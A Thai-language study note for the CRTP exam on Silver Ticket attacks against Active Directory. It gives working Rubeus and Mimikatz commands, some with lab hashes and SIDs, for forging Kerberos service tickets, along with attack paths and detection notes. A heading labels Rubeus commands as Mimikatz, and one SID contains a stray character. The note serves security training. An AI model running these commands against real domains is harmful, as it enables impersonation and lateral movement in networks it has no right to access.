
## [[แต่ละ Service จะเข้าตียังไง]]
## 🎯 อยู่ที่ขั้นตอนไหน (Attack Phase)

- **Lateral Movement / Persistence** — ใช้หลังจากได้ hash ของ service account มาแล้ว เพื่อเข้าถึง service นั้นโดยตรงโดยไม่ผ่าน DC เลย
    
- เปรียบเทียบ: จำ Golden Ticket ที่เปรียบเหมือน **"ปลอมตราประทับหลวง"** แล้วออกใบอนุญาตได้ทุกอย่างใช่ไหมครับ? Silver Ticket คือ **"ปลอมตราประทับของร้านค้าเดียว"** — แทนที่จะปลอมตราหลวง คุณขโมยตราของ **"ร้านอาหารชั้น 3"** (service account) มาแล้วปลอมใบเสร็จของร้านนั้นโดยเฉพาะ
    
    ข้อดีคือ **ไม่ต้องผ่านแผนกออกบัตร (DC) เลยแม้แต่ครั้งเดียว** เพราะร้านอาหารตรวจตราตัวเองโดยไม่ต้องถามส่วนกลาง — เงียบกว่า Golden Ticket มาก แต่ใช้ได้แค่ร้านนั้นร้านเดียว
    

> 💡 **ทำไม Silver Ticket ถึงไม่ต้องผ่าน DC?** ใน Kerberos ปกติ ตอน client จะเข้าใช้ service จะต้องนำ TGT ไปแลก Service Ticket ที่ DC ก่อน — แต่ Silver Ticket คือการ **ปลอม Service Ticket ขึ้นมาตรงๆ เลย** โดยใช้ hash ของ service account เข้ารหัสเอง DC ไม่รู้เรื่องด้วยซ้ำว่ามีตั๋วนี้อยู่

## 🔑 เงื่อนไขที่ต้องมี (Prerequisites)

- [ ] สิทธิ์ที่ต้องมี: ต้องได้ **NTLM hash ของ service account** มาก่อน (เช่น จาก Kerberoasting, DCSync, หรือ dump memory)
- [ ] เครื่องมือที่ต้องมี: Mimikatz หรือ Rubeus
- [ ] ข้อมูลที่ต้องรู้ล่วงหน้า:
    - **NTLM hash ของ service account** (เช่น hash ของ `MSSQL$`, `IIS_IUSRS`)
    - **Domain SID** (เหมือน Golden Ticket)
    - **SPN ของ service เป้าหมาย** (เช่น `CIFS/fileserver.corp.local`)
    - **ชื่อ computer ที่รัน service นั้น**

## ⚔️ คำสั่งโจมตี (Attack Command)

**วิธีที่ 1: Mimikatz**

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:http/dcorp-dc.dollarcorp.moneycorp.local /rc4:c6a60b67476b36ad7838d7875c33c2c3 /sid:S-1-5-21-719815819-3726368948-3917688648 /ldap /user:Administrator /domain:dollarcorp.moneycorp.local /ptt
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver /service:http/dcorp-dc.dollarcorp.moneycorp.local /rc4:834ab687d4ebfd9f66af13ad9f069bd9 /sid:S-1-5-21-719815819-3726368948-ี3917688648 /user:Administrator /id:500 /pgid:513 /domain:dollarcorp.moneycorp.local /netbios:dcorp /dc:DCORP-DC.dollarcorp.moneycorp.local /ptt
```

**อธิบายทีละ parameter:**

```
/user:Administrator     → ชื่อ user ที่อยากปลอมเป็น (เลือกเองได้)
/domain:corp.local      → ชื่อโดเมน
/sid:S-1-5-21-xxx       → Domain SID
/target:fileserver...   → เครื่องที่รัน service นั้น
/service:CIFS           → ชื่อ service ที่จะปลอมตั๋วเข้า
/rc4:<hash>             → NTLM hash ของ service account (ไม่ใช่ krbtgt!)
/ticket:silver.kirbi    → บันทึกตั๋วเป็นไฟล์
```

**วิธีที่ 2: Rubeus**

```powershell
Rubeus.exe silver /user:Administrator /service:CIFS/fileserver.corp.local /rc4:<service_account_NTLM_hash> /sid:S-1-5-21-xxxxxxxxxx /domain:corp.local /ptt
```

**นำตั๋วไปใช้ (ถ้าบันทึกเป็นไฟล์ .kirbi)**

```powershell
mimikatz # kerberos::ptt silver.kirbi
```

**ทดสอบว่าใช้งานได้จริง**

```powershell
# ถ้า service เป็น CIFS ลองเข้า file share ได้เลย
ls \\fileserver.corp.local\C$
```

## ✅ ผลลัพธ์ที่ได้ (What You Get)

- ตั๋วที่บอกว่า **"Administrator ต้องการเข้า CIFS บน fileserver"** — ปลอมขึ้นมาเองโดยไม่ผ่าน DC เลย
- เข้าถึง **service นั้น service เดียว** ด้วยสิทธิ์ของ user ที่ระบุ (เช่น Administrator)
- **DC ไม่รู้ว่าตั๋วนี้มีอยู่** เพราะไม่ได้ผ่านการออกตั๋วจาก DC เลย → ตรวจจับยากกว่า Golden Ticket มาก

## ➡️ ขั้นต่อไป (Next Step / Attack Path)

- ถ้า service เป็น **CIFS** บน DC → เข้าถึง file share บน DC ได้ → dump ข้อมูลสำคัญต่อ
- ถ้า service เป็น **HOST** → รันคำสั่งบนเครื่องนั้นได้ (เหมือน psexec)
- ถ้า service เป็น **LDAP** บน DC → ทำ **[[DCSync]]** ต่อได้ทันที
- ถ้า service เป็น **MSSQL** → เข้าถึงฐานข้อมูลได้โดยตรง

## 🛡️ ร่องรอยที่ทิ้งไว้ (Detection Notes)

- **ยากตรวจจับมากที่สุดในบรรดาทุก ticket attack** เพราะ traffic ทั้งหมด**ไม่ผ่าน DC เลย** ไม่มี Event ID 4768/4769 เกิดขึ้นบน DC เลยแม้แต่ครั้งเดียว
- สิ่งที่จับได้คือ **ตั๋วที่มีอายุผิดปกติ** (เช่น default Mimikatz ตั้ง 10 ปี) หรือ **ตั๋วที่ไม่มี PAC (Privilege Attribute Certificate)** ซึ่ง endpoint security บางตัวจับได้
- ตรวจจับได้ที่ **เครื่อง service ปลายทาง** ไม่ใช่ DC — ต้องเปิด audit บนทุกเครื่อง ไม่ใช่แค่ DC

## 💡 จุดที่ต้องระวัง / คำถามที่ชอบออกสอบ

- **คำถามฮิตที่สุด:** "Silver Ticket ต่างจาก Golden Ticket ยังไง?" → ตอบได้เลยว่า:

||Golden Ticket|Silver Ticket|
|---|---|---|
|**ปลอมด้วย hash ของ**|**krbtgt** (ตราประทับหลวง)|**service account** (ตราประทับร้านเดียว)|
|**ใช้ได้กับ**|**ทุก service ทั้งโดเมน**|**service ที่ระบุเท่านั้น**|
|**ผ่าน DC ไหม**|ต้องผ่าน DC ตอนแลก TGS|**ไม่ผ่าน DC เลย**|
|**ตรวจจับง่ายแค่ไหน**|ยาก (มี log บน DC บ้าง)|**ยากมาก** (ไม่มี log บน DC เลย)|
|**ต้องการ hash อะไร**|krbtgt hash|service account hash|
|**อันตรายระดับไหน**|สูงสุด (ทั้งโดเมน)|ต่ำกว่า (แค่ service เดียว)|

- **Service ที่นิยมทำ Silver Ticket ด้วย (ข้อสอบชอบถาม):**

|Service|SPN|ทำอะไรได้|
|---|---|---|
|File Share|`CIFS`|เข้าถึงไฟล์ทุกโฟลเดอร์บนเครื่องนั้น|
|Remote PowerShell|`HOST` + `WSMAN`|รันคำสั่งได้เหมือน psexec|
|SQL Server|`MSSQLSvc`|เข้าถึง database โดยตรง|
|LDAP|`LDAP`|ทำ DCSync ได้ถ้า target เป็น DC|
|Remote Desktop|`TERMSRV`|RDP เข้าเครื่องได้เลย|

- **จุดที่คนพลาดบ่อย:** Silver Ticket ต้องการ **hash ของ computer account** ด้วยในบางกรณี — เช่น ถ้าจะทำ Silver Ticket สำหรับ `CIFS` บน `fileserver` ต้องใช้ hash ของ **`FILESERVER$`** (computer account) ไม่ใช่ hash ของ user ที่ login อยู่บนเครื่องนั้น เพราะ Windows service หลายตัวรันในนาม computer account ไม่ใช่ user account

---

**เปรียบเทียบ Ticket Attack ทั้งหมดที่เรียนมา:**

```
ได้ krbtgt hash มา
        │
        ▼
  Golden Ticket
  (ปลอมตราหลวง)
  ใช้ได้ทั้งโดเมน
  ผ่าน DC บ้าง
        
ได้ service account hash มา
        │
        ▼
  Silver Ticket
  (ปลอมตราร้านเดียว)
  ใช้ได้แค่ service นั้น
  ไม่ผ่าน DC เลย → เงียบกว่า

ได้ TGT ของคนอื่นมา (จาก Unconstrained Delegation)
        │
        ▼
  Pass-the-Ticket
  (เอาตั๋วจริงของคนอื่นมาใช้)
  ใช้ได้ทุกที่ที่ตั๋วนั้นเข้าได้
```

อยากเรียนต่อเรื่อง **Pass-the-Hash / Pass-the-Ticket** ต่อไหมครับ? เป็นท่าที่ใช้ของที่ดึงมาได้ทั้งหมดนี้ไป "เดินทาง" ระหว่างเครื่องในโดเมน หรือจะไปเรื่อง **Domain Trust Abuse** ก็ได้ครับ (Trust คือเรื่องที่ CRTP ชอบออกตอนท้ายๆ เลย เป็น advanced topic ที่สำคัญมาก)